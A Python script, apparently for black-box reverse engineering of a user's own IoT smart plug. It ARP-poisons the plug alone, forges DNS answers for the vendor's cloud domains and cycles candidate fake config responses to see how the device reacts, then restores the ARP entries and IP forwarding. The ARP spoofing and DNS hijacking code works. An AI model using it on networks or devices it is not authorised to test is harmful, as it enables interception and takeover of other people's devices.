# -*- coding: utf-8 -*-
"""
假服务器 · configinfonew 系统化穷举（T6 黑盒升级版 / 只读）
======================================================
在「只骗插座一台」安全骨架上，对设备每 6s 的 configinfonew 请求，
按**系统化维度**回候选响应，观察设备行为是否变化：
  - 是否停止 6s 重连（可能「配置被接受」）
  - 是否发起新 TCP 连接 / 连到我们广告的 server:port（可能进入长连接/心跳）
  - 是否请求新路径（可能拉取开关/状态接口）

维度（见候选矩阵 C1..C20）：
  ① HTTP 层：状态码 200 / 204；Content-Type text/plain / application/json；Connection close/keep-alive
  ② Body 形态：空 / 纯文本 / JSON 扁平 / JSON 嵌套 / 带 server+port / 带 sign 占位
  ③ 语义假设：中性 ack  vs  「让设备去连本机某端口」vs  「回显 devID/sID」

⚠️ 安全约束（沿用 设备7788配置响应探测.py 的 route 1 + 用户 D5 规则）：
  - 全程只读试探：只回「配置响应体」，**绝不发送任何开关控制指令**。
  - 候选体均为中性配置值，不含 switch/on/off 之类命令字段。
  - 单播 ARP 只骗插座一台；DNS 抢答只答目标域名；finally 还原网关与转发。
  - 真实下发开关前必须先空载验证，本脚本不负责下发。

方案 B 结论（已算）：设备请求 sign = sha256(13 种组合) 全部不匹配 → sign 含静态 secret。
  → 若响应也需 valid sign，本穷举最多只能验证「结构层」是否被接受；secret 门需硬件 dump 固件才能过。

用法（管理员 PowerShell，conda python）：
  E:\\programdata\\anaconda3\\python.exe 假服务器_configinfonew系统穷举.py --selftest
  E:\\programdata\\anaconda3\\python.exe 假服务器_configinfonew系统穷举.py --minutes 8 --rotate-sec 22
  E:\\programdata\\anaconda3\\python.exe 假服务器_configinfonew系统穷举.py --minutes 6 --only C12,C13
  E:\\programdata\\anaconda3\\python.exe 假服务器_configinfonew系统穷举.py --list
"""
import argparse, datetime, json, os, socket, subprocess, sys, threading, time, traceback

HERE = os.path.dirname(os.path.abspath(__file__))
PLUG_IP = "<PLUG_IP_1>"
PLUG_MAC = "<PLUG_MAC_1>"
GW_IP = "<LAN_IP>"
GW_MAC = "00:bb:1c:61:fc:d8"
LOCAL_IP = "<HOST_IP>"
LOCAL_MAC = "4c:1d:96:6e:1c:84"
IFINDEX = 19
TARGET_DOMAINS = ("smartplug.sgcall.cn", "zdsh.sgcall.cn",
                  "www.zdsh.sgcall.cn", "gdt.a-box.com.cn", "a-box.com.cn", "sgcall.cn")
# 设备可能回连的端口（我们开监听捕捉）
COMPANION_PORTS = (9193, 9527, 1883, 8080, 8888, 10000, 7788)

# ===================== 系统化候选矩阵 =====================
# 字段：id, 维度标签, status, ctype, conn, body
# status=204 时 body 必须为 ""（HTTP 规定 204 无 body）
CANDIDATES = [
    # —— 维度①+②：最小中性 ack（只验 HTTP 层是否认 200/204）——
    dict(id="C1", tag="204 空body", status=204, ctype="text/plain", conn="close", body=""),
    dict(id="C2", tag="200 空body", status=200, ctype="text/plain", conn="close", body=""),
    dict(id="C3", tag="200 纯文本OK", status=200, ctype="text/plain", conn="close", body="OK"),
    dict(id="C4", tag="200 纯文本1", status=200, ctype="text/plain", conn="close", body="1"),
    # —— 维度②：JSON 扁平（常见国产 IoT 返回）——
    dict(id="C5", tag="JSON {code:0}", status=200, ctype="application/json", conn="close", body='{"code":0,"msg":"ok"}'),
    dict(id="C6", tag="JSON {code:'0'}", status=200, ctype="application/json", conn="close", body='{"code":"0","msg":"ok"}'),
    dict(id="C7", tag="JSON {status:0}", status=200, ctype="application/json", conn="close", body='{"status":0,"message":"success"}'),
    dict(id="C8", tag="JSON {ret:0}", status=200, ctype="application/json", conn="close", body='{"ret":0}'),
    dict(id="C9", tag="JSON {result:0}", status=200, ctype="application/json", conn="close", body='{"result":0,"success":true}'),
    # —— 维度②：JSON 嵌套 data ——
    dict(id="C10", tag="JSON {code:0,data:{}}", status=200, ctype="application/json", conn="close", body='{"code":0,"data":{}}'),
    dict(id="C11", tag="JSON {code:0,data:{status:0}}", status=200, ctype="application/json", conn="close", body='{"code":0,"data":{"status":0}}'),
    # —— 维度③：server/port 重定向（让设备去连本机长连接端口）——
    dict(id="C12", tag="server:port->9193", status=200, ctype="application/json", conn="close", body='{"server":"<HOST_IP>","port":9193}'),
    dict(id="C13", tag="server:port->9527(ABox)", status=200, ctype="application/json", conn="close", body='{"server":"<HOST_IP>","port":9527}'),
    dict(id="C14", tag="ip:port->9527", status=200, ctype="application/json", conn="close", body='{"ip":"<HOST_IP>","port":9527}'),
    dict(id="C15", tag="url->9193", status=200, ctype="application/json", conn="close", body='{"url":"http://<HOST_IP>:9193/"}'),
    dict(id="C16", tag="host:port->9193", status=200, ctype="application/json", conn="close", body='{"host":"<HOST_IP>","port":9193}'),
    # —— 维度②+③：回显 devID/sID（部分平台用回显确认绑定）——
    dict(id="C17", tag="echo devID", status=200, ctype="application/json", conn="close", body='{"code":0,"devID":"<PLUG_MAC_1>","sID":"13773901043"}'),
    dict(id="C18", tag="echo + heartbeat", status=200, ctype="application/json", conn="close", body='{"code":0,"devID":"<PLUG_MAC_1>","heartbeat":30}'),
    # —— 维度③：sign 占位（验证响应是否需 valid sign；secret 未知必失败→确认门）——
    dict(id="C19", tag="code:0 + sign占位", status=200, ctype="application/json", conn="close", body='{"code":0,"sign":"0000000000000000000000000000000000000000000000000000000000000000"}'),
    # —— 维度①：keep-alive（部分固件读完才断，需持续连接）——
    dict(id="C20", tag="200 keep-alive JSON", status=200, ctype="application/json", conn="keep-alive", body='{"code":0,"msg":"ok"}'),
]

events = []
lock = threading.Lock()
stop = threading.Event()
STATE = {"idx": 0, "list": list(CANDIDATES), "rotate_sec": 22, "fixed": None,
         "last_switch": 0, "config_req_times": [], "new_ports": set(),
         "new_paths": set(), "companion_hits": []}


RTLOG = os.path.join(HERE, "configinfonew穷举_实时.log")


def log(s):
    line = "[%s] %s" % (datetime.datetime.now().strftime("%H:%M:%S"), s)
    with lock:
        events.append(line)
    print(line, flush=True)
    try:
        with open(RTLOG, "a", encoding="utf-8") as _f:
            _f.write(line + "\n")
    except Exception:
        pass


def resolve_gw_mac():
    try:
        r = subprocess.run(["arp", "-a"], capture_output=True, timeout=10)
        txt = (r.stdout or b"").decode("gbk", "replace")
        import re
        m = re.search(re.escape(GW_IP) + r"\s+([0-9a-fA-F]{2}(?:-[0-9a-fA-F]{2}){5})", txt)
        if m:
            return m.group(1).lower().replace("-", ":")
    except Exception:
        pass
    return GW_MAC


def forwarding(on):
    val = "enabled" if on else "disabled"
    try:
        r = subprocess.run(["netsh", "interface", "ipv4", "set", "interface",
                            str(IFINDEX), "forwarding=" + val], capture_output=True, timeout=20)
        return r.returncode == 0
    except Exception as e:
        log("⚠️ 设置 IP 转发失败: %s" % e)
        return False


def current_forwarding():
    try:
        r = subprocess.run(["netsh", "interface", "ipv4", "show", "interface", str(IFINDEX)],
                           capture_output=True, timeout=20)
        t = (r.stdout or b"").decode("gbk", "replace")
        import re
        m = re.search(r"Forwarding\s*:\s*(\w+)", t, re.I)
        return "enabled" if (m and m.group(1).lower() == "enabled") else "disabled"
    except Exception:
        return "disabled"


def check_deps():
    try:
        from scapy.all import (Ether, ARP, IP, UDP, TCP, Raw, DNS, DNSQR,
                               DNSRR, sendp, sniff, conf, get_if_list)
        ifaces = get_if_list()
        if not ifaces:
            print("❌ scapy 已装但找不到接口（Npcap 未启动？）")
            return None
        return dict(Ether=Ether, ARP=ARP, IP=IP, UDP=UDP, TCP=TCP, Raw=Raw,
                    DNS=DNS, DNSQR=DNSQR, DNSRR=DNSRR, sendp=sendp,
                    sniff=sniff, conf=conf, ifaces=ifaces)
    except ImportError:
        print("❌ 缺 scapy：pip install scapy + 装 Npcap")
        return None


def pick_iface(S):
    try:
        for ni in S["conf"].ifaces.values():
            desc = "%s %s" % (getattr(ni, "description", "") or "", getattr(ni, "name", "") or "")
            if any(k in desc for k in ("AX200", "WLAN", "Wi-Fi", "无线")):
                return getattr(ni, "name", str(ni))
    except Exception:
        pass
    return S["conf"].iface or S["ifaces"][0]


def make_poison(S, gw_mac):
    return (S["Ether"](dst=PLUG_MAC, src=LOCAL_MAC) /
            S["ARP"](op=2, psrc=GW_IP, pdst=PLUG_IP, hwsrc=LOCAL_MAC, hwdst=PLUG_MAC))


def make_restore(S, gw_mac):
    return (S["Ether"](dst=PLUG_MAC, src=gw_mac) /
            S["ARP"](op=2, psrc=GW_IP, pdst=PLUG_IP, hwsrc=gw_mac, hwdst=PLUG_MAC))


def poison_loop(S, iface, gw_mac):
    pkt = make_poison(S, gw_mac)
    n = 0
    while not stop.is_set():
        try:
            S["sendp"](pkt, iface=iface, verbose=False)
            n += 1
            if n == 1 or n % 15 == 0:
                log("已发单播 ARP 应答 %d 次（仅 dst=%s）" % (n, PLUG_MAC))
        except Exception as e:
            log("⚠️ ARP 发送失败: %s" % e)
            break
        stop.wait(2.0)


def restore(S, iface, gw_mac):
    try:
        S["sendp"](make_restore(S, gw_mac), iface=iface, count=5, inter=0.2, verbose=False)
        log("✅ 已发 5 个恢复 ARP（真网关 %s）" % gw_mac)
    except Exception as e:
        log("⚠️ 恢复 ARP 失败: %s" % e)


def current_cand():
    lst = STATE["list"]
    if STATE["fixed"] is not None:
        return STATE["fixed"]
    return lst[STATE["idx"] % len(lst)]


def build_resp(cand):
    if cand["status"] == 204:
        return ("HTTP/1.0 204 No Content\r\nConnection: %s\r\n\r\n" % cand["conn"]).encode("utf-8")
    body_b = cand["body"].encode("utf-8")
    return ("HTTP/1.0 %d OK\r\nContent-Type: %s\r\nContent-Length: %d\r\nConnection: %s\r\n\r\n%s"
            % (cand["status"], cand["ctype"], len(body_b), cand["conn"], cand["body"])).encode("utf-8")


def start_7788():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind(("0.0.0.0", 7788))
        s.listen(16)
        s.settimeout(1.0)
        log("✅ 7788 假服务器监听 0.0.0.0")
    except Exception as e:
        log("⚠️ 7788 监听失败: %s" % e)
        return

    def handle(c):
        c.settimeout(2.0)
        try:
            data = b""
            while len(data) < 4096:
                try:
                    d = c.recv(4096)
                except socket.timeout:
                    break
                except OSError:
                    break
                if not d:
                    break
                data += d
                if b"\r\n\r\n" in data and len(data) > 180:
                    break
            if not data:
                return
            cand = current_cand()
            STATE["config_req_times"].append(time.time())
            try:
                reqline = data.split(b"\r\n")[0].decode("utf-8", "replace")
            except Exception:
                reqline = data[:60].decode("utf-8", "replace")
            log("★★★ configinfonew <- %s | 候选 %s %s" % (PLUG_IP, cand["id"], cand["tag"]))
            log("     请求: %s" % reqline)
            try:
                c.sendall(build_resp(cand))
                log("     -> 回 %d/%s (%d字节): %r" % (cand["status"], cand["ctype"],
                                                         len(cand["body"]), cand["body"][:80]))
            except Exception as e:
                log("     ⚠️ 回包失败: %s" % e)
        finally:
            try:
                c.close()
            except Exception:
                pass

    def loop():
        while not stop.is_set():
            try:
                c, addr = s.accept()
            except (socket.timeout, OSError):
                continue
            threading.Thread(target=handle, args=(c,), daemon=True).start()

    threading.Thread(target=loop, daemon=True).start()


def start_companion():
    """监听若干端口，捕捉设备是否连到我们广告的 server:port。"""
    for p in COMPANION_PORTS:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("0.0.0.0", p))
            s.listen(8)
            s.settimeout(1.0)

            def loop(s, p):
                while not stop.is_set():
                    try:
                        c, addr = s.accept()
                    except (socket.timeout, OSError):
                        continue
                    if addr[0] == PLUG_IP:
                        with lock:
                            STATE["companion_hits"].append((p, time.time()))
                        log("★设备连到伴随端口 %d（对应候选可能让设备去连此端口！）" % p)
                    try:
                        c.close()
                    except Exception:
                        pass

            threading.Thread(target=loop, args=(s, p), daemon=True).start()
            log("✅ 伴随监听 :%d" % p)
        except Exception as e:
            log("⚠️ 伴随端口 %d 监听失败: %s" % (p, e))


def rotate_daemon():
    last_idx = -1
    while not stop.is_set():
        time.sleep(1.0)
        if STATE["fixed"] is not None:
            continue
        now = time.time()
        if now - STATE["last_switch"] >= STATE["rotate_sec"]:
            STATE["idx"] += 1
            STATE["last_switch"] = now
            c = STATE["list"][STATE["idx"] % len(STATE["list"])]
            log("⟳ 轮换候选 -> %s %s" % (c["id"], c["tag"]))
        if STATE["config_req_times"]:
            gap = now - STATE["config_req_times"][-1]
            if gap > 15 and last_idx != STATE["idx"]:
                prev = STATE["list"][(STATE["idx"] - 1) % len(STATE["list"])]
                log("★行为变化：候选 %s %s 后设备停止 6s 重连（可能配置被接受）" % (prev["id"], prev["tag"]))
                last_idx = STATE["idx"]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--minutes", type=int, default=8)
    ap.add_argument("--rotate-sec", type=int, default=22)
    ap.add_argument("--only", default="", help="只试指定候选 id，逗号分隔，如 C12,C13")
    ap.add_argument("--list", action="store_true", help="列出候选矩阵后退出")
    ap.add_argument("--selftest", action="store_true")
    args = ap.parse_args()

    if args.list:
        print("候选矩阵（%d 个）：" % len(CANDIDATES))
        for c in CANDIDATES:
            print("  %s  %-28s [%d %s %s] %s" % (c["id"], c["tag"], c["status"],
                                                  c["ctype"], c["conn"], c["body"][:50]))
        return 0

    try:
        open(RTLOG, "w", encoding="utf-8").close()
    except Exception:
        pass

    log("=" * 78)
    log(" 假服务器 configinfonew 系统化穷举（T6 黑盒升级 / 只读）")
    log("=" * 78)

    S = check_deps()
    if S is None:
        return 1
    if args.selftest:
        log("=== SELFTEST：验证 scapy/Npcap 二层收发（不投毒、不改转发）===")
        iface = pick_iface(S)
        try:
            pkts = S["sniff"](iface=iface, timeout=2, store=True, count=3)
            log("✅ 被动抓包 2s -> %d 包" % len(pkts))
        except Exception as e:
            log("❌ sniff 失败: %s" % e)
            return 1
        return 0

    lst = list(CANDIDATES)
    if args.only:
        ids = [x.strip().upper() for x in args.only.split(",") if x.strip()]
        lst = [c for c in CANDIDATES if c["id"] in ids]
        if not lst:
            print("❌ --only 无匹配候选"); return 1
    STATE["list"] = lst
    STATE["rotate_sec"] = args.rotate_sec
    STATE["last_switch"] = time.time()
    log("本轮候选(%d): %s" % (len(lst), [c["id"] for c in lst]))

    start_7788()
    start_companion()
    threading.Thread(target=rotate_daemon, daemon=True).start()

    gw_mac = resolve_gw_mac()
    iface = pick_iface(S)
    log("真网关 MAC=%s | 接口=%s | 本机 %s/%s" % (gw_mac, iface, LOCAL_IP, LOCAL_MAC))

    orig_fwd = current_forwarding()
    # 本次测试不需要 IP 转发：ARP 毒化让插座把本机当网关，configinfonew 直连本机 IP:7788，
    # DNS 由我们手工构造应答；转发失败仅告警、不放弃。
    if not forwarding(True):
        log("⚠️ 无法开 IP 转发，继续（本次测试不需要转发）")

    DNS = S["DNS"]; DNSQR = S["DNSQR"]; DNSRR = S["DNSRR"]
    IP = S["IP"]; UDP = S["UDP"]; TCP = S["TCP"]; Raw = S["Raw"]

    def on_pkt(pkt):
        if not pkt.haslayer(IP):
            return
        ip = pkt[IP]
        if ip.src != PLUG_IP and ip.dst != PLUG_IP:
            return
        if pkt.haslayer(DNS):
            dns = pkt[DNS]
            try:
                if dns.qr == 0 and pkt.haslayer(DNSQR):
                    q = pkt[DNSQR].qname.decode("utf-8", "ignore").rstrip(".")
                    if q and any(d in q.lower() for d in TARGET_DOMAINS) and ip.src == PLUG_IP:
                        resp = (S["Ether"](dst=PLUG_MAC, src=LOCAL_MAC) /
                                IP(src=ip.dst, dst=ip.src) /
                                UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                                DNS(id=dns.id, qr=1, aa=1, qd=dns.qd,
                                    an=DNSRR(rrname=pkt[DNSQR].qname, type="A", ttl=60,
                                             rdata=LOCAL_IP)))
                        S["sendp"](resp, iface=iface, verbose=False)
                        log("  ★DNS 抢答 %s -> %s" % (q, LOCAL_IP))
            except Exception as e:
                log("  DNS 异常: %s" % e)
            return
        if pkt.haslayer(TCP):
            dport = pkt[TCP].dport
            sport = pkt[TCP].sport
            flags = str(pkt[TCP].flags)
            if ip.src == PLUG_IP and dport not in (53, 7788) and dport not in COMPANION_PORTS and flags == "S":
                STATE["new_ports"].add(dport)
                log("★设备发起新连接 dport=%d（可能进入长连接/心跳）" % dport)
            if pkt.haslayer(Raw):
                payload = bytes(pkt[Raw].load)
                if b"GET " in payload and b"/web/configinfonew" not in payload:
                    p = payload.split(b" ")[1].decode("utf-8", "ignore")
                    if p not in STATE["new_paths"]:
                        STATE["new_paths"].add(p)
                        log("★设备请求新路径: %s" % p)

    t = threading.Thread(target=poison_loop, args=(S, iface, gw_mac), daemon=True)
    t.start()
    time.sleep(1.0)
    log(">>> 抓包 %d 分钟，DNS 抢答+7788+伴随端口 已开，候选轮询中..." % args.minutes)
    try:
        S["sniff"](iface=iface, filter="host %s" % PLUG_IP, prn=on_pkt,
                   store=False, timeout=args.minutes * 60)
    except Exception as e:
        log("⚠️ 抓包异常: %s" % e)
    finally:
        log("<<< 结束，开始恢复")
        stop.set()
        t.join(timeout=3)
        restore(S, iface, gw_mac)
        forwarding(orig_fwd == "enabled")
        report = [
            "=" * 78, " configinfonew 系统化穷举报告 %s" % datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "=" * 78,
            " 候选: %s" % [c["id"] for c in STATE["list"]],
            " configinfonew 请求次数: %d" % len(STATE["config_req_times"]),
            " 设备连到伴随端口(本机广告): %s" % (sorted(set(p for p, _ in STATE["companion_hits"])) or "无"),
            " 观察到新端口(非53/7788/伴随): %s" % (sorted(STATE["new_ports"]) or "无"),
            " 观察到新路径: %s" % (sorted(STATE["new_paths"]) or "无"),
            " 已恢复: 5 ARP + IP 转发=%s" % orig_fwd,
            " 判读: 若『停止重连』/『连到伴随端口』/『新端口/新路径』出现，对应候选可能生效，需定点复现。",
            "       若 C19(sign占位) 也无变化，且所有候选都 6s 重连 → 响应需 valid sign(含secret)，本路封顶，转硬件 dump。",
            "",
        ] + events + ["=" * 78]
        path = os.path.join(HERE, "configinfonew穷举_最新.txt")
        with open(path, "w", encoding="utf-8-sig") as f:
            f.write("\n".join(report) + "\n")
        print("\n  TXT: %s" % path)
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n  用户中断")
        sys.exit(1)
    except SystemExit:
        raise
    except Exception:
        tb = traceback.format_exc()
        try:
            with open(os.path.join(HERE, "configinfonew穷举_错误.txt"), "w", encoding="utf-8") as _f:
                _f.write(tb)
        except Exception:
            pass
        print(tb)
        sys.exit(1)
